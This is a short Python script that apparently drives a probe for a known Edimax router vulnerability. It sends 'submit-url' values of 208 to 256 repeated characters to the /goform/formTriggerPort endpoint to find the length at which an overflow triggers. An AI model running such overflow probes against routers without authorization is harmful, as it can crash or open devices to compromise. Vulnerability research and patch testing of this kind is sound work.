import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-redirect-threshold.json'
cases = []
for n in (208, 216, 224, 232, 240, 248, 256):
    cases.append({'name':f'formTriggerPort_submiturl_{n}','path':'/goform/formTriggerPort','body':f'submit-url={"A"*n}','markers':[]})
p.CASES = cases
p.main()
